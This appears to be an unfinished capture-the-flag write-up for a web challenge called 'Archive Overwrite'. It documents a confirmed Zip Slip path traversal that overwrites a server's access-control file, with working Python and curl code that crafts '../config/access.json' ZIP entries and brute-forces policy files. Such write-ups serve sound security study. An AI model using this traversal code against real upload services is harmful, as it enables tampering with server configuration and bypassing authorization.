# Archive Overwrite — Solution Notes

| | |
|---|---|
| **Category** | Web |
| **Points** | 450 |
| **Type** | DynamicContainer (isolated HTTP service, internal port 8080) |
| **Status** | ❌ **Not solved.** The ZIP path traversal (Zip Slip) is confirmed, but we never found the `access.json` content that unlocks `/workspace`. |
| **Files** | `pcc-026-archive-overwrite/briefing.txt`; WIP harness: `exploit.py` |

## Flag

**Not obtained.**

---

## Vulnerability / Concept

**Zip Slip (archive path traversal).** The server unpacks every ZIP entry to `/uploads/<entry name>` without stripping `..` from the name. An entry named `../config/access.json` lands on `/config/access.json`, the authorization file that `GET /workspace` reads.

The briefing says so directly:

> POST /upload JSON archive containing base64 ZIP bytes. GET /workspace. The workspace root is /uploads and config is /config/access.json.

Planned kill chain: overwrite `access.json` with a policy that grants our anonymous request access, then call `GET /workspace`, which should return the `PCC{...}` receipt.

---

## What we know about the service (observed)

| Request | Response |
|---|---|
| `GET /` | `{"name":"Archive Overwrite","story":"...","api":"POST /upload JSON archive containing base64 ZIP bytes. GET /workspace. ..."}` |
| `GET /health` | `{"status":"ok"}` |
| `GET /workspace` (fresh instance) | `200 {"error": "visitor"}` |
| `POST /upload {"archive": "<b64 zip>"}` | `200 {"uploaded": true}` |
| `POST /upload` with no Content-Type, bad JSON, no `archive` key, bad base64, or non-ZIP bytes | `400 {"error":"request rejected"}` |
| Any other path (`/flag`, `/config/access.json`, `/uploads`, `/workspace/x`, …) | `200 {"error": "unknown route"}` |
| `PUT` / `PATCH` / `OPTIONS` / `HEAD` / `TRACE` | `501` (stock Python `BaseHTTP` page) |
| `POST /workspace`, `DELETE /workspace` | same as GET: `{"error": "visitor"}` |

The `Server:` header is `BaseHTTP/0.6 Python/3.12.14`, i.e. a plain Python `http.server` app.

---

## Step-by-step Procedure (reproduce up to the blocking point)

### 0. Reach the instance

```bash
python D:/buraq-ctf/_platform/ctf.py @m21 proxy <ENTRY_ID> 10003
BASE=http://127.0.0.1:10003
curl -s $BASE/            # should print the "Archive Overwrite" banner
curl -s $BASE/workspace   # {"error": "visitor"}
```

### 1. Build a ZIP that contains a traversal entry

Python's `zipfile.writestr()` stores the name exactly as given, `../` included:

```bash
python - <<'EOF' > body.json
import io, zipfile, base64, json
cfg = {"visitor": True}                        # <- candidate policy goes here
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as z:
    z.writestr("../config/access.json", json.dumps(cfg))
print(json.dumps({"archive": base64.b64encode(buf.getvalue()).decode()}))
EOF
```

### 2. Upload it

```bash
curl -s -X POST $BASE/upload -H 'Content-Type: application/json' --data @body.json
# {"uploaded": true}
```

### 3. Re-check the workspace

```bash
curl -s -i $BASE/workspace
```

### 4. Prove that the traversal works (oracle)

Upload a config that is **not a JSON object** (`not json`, `null`, `""`, `1`, `true`, `[]`) and `/workspace` changes behaviour:

| `../config/access.json` content | `GET /workspace` afterwards |
|---|---|
| (original, untouched) | `200 {"error": "visitor"}` |
| invalid JSON / `null` / `""` / `1` / `true` / `[]` | **`400 {"error":"request rejected"}`** |
| any JSON object (`{}`, `{"role":"admin"}`, …) | `200 {"error": "visitor"}` |

So:
- the entry really overwrites `/config/access.json`;
- `/workspace` re-reads and parses the file on every request;
- the file must be a JSON **object**; anything else breaks the handler.

> ⚠️ A broken config stays broken. Reset it by uploading `{}` again, or stop and restart the container. The platform rate-limits container operations and answers `429 Container operation too often`.

### 5. Find the policy schema (**this is where we got stuck**)

Every JSON-object config we tried still produced `{"error": "visitor"}`. Full list below.

---

## What was tried (all returned `{"error": "visitor"}` unless noted)

**Config contents written to `../config/access.json`:**
- `{}`, `{"visitor": true}`, `{"visitor": false}`, `{"visitor": null}`, `{"visitor": 0}`
- `{"role": "admin"}`, `{"role": "visitor"}`, `{"authorized": true, "role": "admin"}`
- `{"access": true}`, `{"deny": false}`, `{"allow": "all"}`, `{"visitors": []}`, `{"public": true}`
- `{"mode": 0}`, `{"mode": "open"}`, `{"enabled": true|false}`, `{"disabled": true}`, `{"restrict": false}`, `{"protected": false}`, `{"auth": false}`, `{"auth": "disabled"}`, `{"require_auth": false}`
- Secret-style keys `token` / `password` / `key` / `secret` / `auth` / `code` / `pass` / `api_key` / `access_key` / `access_token`, each set to a known value **and** presented in the request as `Authorization: <v>`, `Authorization: Bearer <v>`, `X-Token`, `Token`, `X-Key`, `X-Api-Key`, `X-Secret`, `X-Access-Key`, `X-Access-Token`, `Cookie: key=<v>`, query string `?token=<v>`, or a JSON body on `POST /workspace`
- Message keys (`error`, `message`, `msg`, `reason`, `detail`, `type`, `status`) set to a marker string. The marker never showed up, so the word `visitor` does not come from the config.

**Other overwrite targets (no visible effect):** `../app/server.py`, `../app/main.py`, `../server.py`, `../main.py`, `../app.py`, `../run.py`, `../handler.py`, `../access.json`, `../../config/access.json`, `../../../config/access.json`, absolute `/config/access.json`, various `flag` / `flag.txt` paths.

**ZIP tricks:** symlink entry pointing at the config (accepted, no effect), NUL byte in the name, very deep directories, very long names. All were accepted with `{"uploaded": true}`. A bare directory entry made `/workspace` return `request rejected`.

**HTTP tricks:** chunked GET, negative `Content-Length` (→ 400), alternative methods (→ 501).

---

## Key Insight (so far)

- **The write primitive is solid.** Overwriting the config definitely works, and `/workspace` re-evaluates it on every request, so no restart is needed.
- `{"error": "visitor"}` means the handler classified us as the *visitor* role. The missing piece is the **exact shape** of the policy that lets that role through. It is probably a mapping from role/principal to permission, because no top-level boolean or secret-key guess worked.

### Untested ideas for whoever picks this up

1. Role-keyed policy shapes:
   `{"visitor": "allow"}`, `{"visitor": ["workspace"]}`, `{"visitor": {"workspace": true}}`,
   `{"roles": {"visitor": ["read"]}}`, `{"allowed_roles": ["visitor"]}`, `{"allow": ["visitor"]}`,
   `{"workspace": ["visitor"]}`, `{"workspace": {"visitor": true}}`, `{"permissions": {"visitor": "read"}}`,
   `{"default_role": "admin"}`, `{"default": "admin"}`, `{"anonymous": "admin"}`, `{"guest": "admin"}`.
2. Values typed differently: role names as lists versus strings, `"*"` wildcards (`{"allow": "*"}`, `{"roles": "*"}`).
3. Make `/workspace` return something other than "visitor" or "request rejected", e.g. a `KeyError` caused by a missing nested key. Any third response would leak the schema.
4. Write a file into the **workspace** itself (`flag`, `index.json`, `receipt`, …) in case `/workspace` lists or serves workspace content once access is granted.

---

## Payload / Commands

### Brute-force loop over candidate configs (resets state between attempts)

```python
import io, zipfile, base64, json, urllib.request

BASE = "http://127.0.0.1:10003"

def upload(name, data):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr(name, data)
    body = json.dumps({"archive": base64.b64encode(buf.getvalue()).decode()}).encode()
    req = urllib.request.Request(BASE + "/upload", body, {"Content-Type": "application/json"})
    return urllib.request.urlopen(req, timeout=10).read().decode()

def workspace():
    try:
        return urllib.request.urlopen(BASE + "/workspace", timeout=10).read().decode()
    except urllib.error.HTTPError as e:
        return f"{e.code} {e.read().decode()}"

candidates = [
    {"visitor": "allow"}, {"visitor": ["workspace"]}, {"roles": {"visitor": ["read"]}},
    {"allowed_roles": ["visitor"]}, {"allow": ["visitor"]}, {"workspace": ["visitor"]},
]
for cfg in candidates:
    upload("../config/access.json", json.dumps(cfg))
    r = workspace()
    print(json.dumps(cfg), "->", r)
    if "PCC{" in r:
        break
    upload("../config/access.json", "{}")   # reset to a parseable state
```

### Traversal proof (should flip `/workspace` to `400 request rejected`)

```bash
python - <<'EOF' > bad.json
import io, zipfile, base64, json
b = io.BytesIO(); z = zipfile.ZipFile(b, "w"); z.writestr("../config/access.json", "not json"); z.close()
print(json.dumps({"archive": base64.b64encode(b.getvalue()).decode()}))
EOF
curl -s -X POST $BASE/upload -H 'Content-Type: application/json' --data @bad.json
curl -s -i $BASE/workspace      # HTTP/1.0 400 ... {"error":"request rejected"}
```

`exploit.py` in this folder is the WebSocket-proxy harness used during the attempt. It uploads `{"authorized": true, "role": "admin"}` through `../config/access.json` and polls a few paths. It does **not** produce the flag.

---

## Verification

- **Traversal confirmed:** writing invalid JSON through `../config/access.json` changes `/workspace` from `200 {"error":"visitor"}` to `400 {"error":"request rejected"}`, and writing `{}` restores it.
- **Success criterion (not reached):** `GET /workspace` returns a body containing `PCC{` followed by 64 uppercase hex characters and `}`. Check it with:
  ```bash
  curl -s $BASE/workspace | grep -oE 'PCC\{[0-9A-F]{64}\}'
  ```
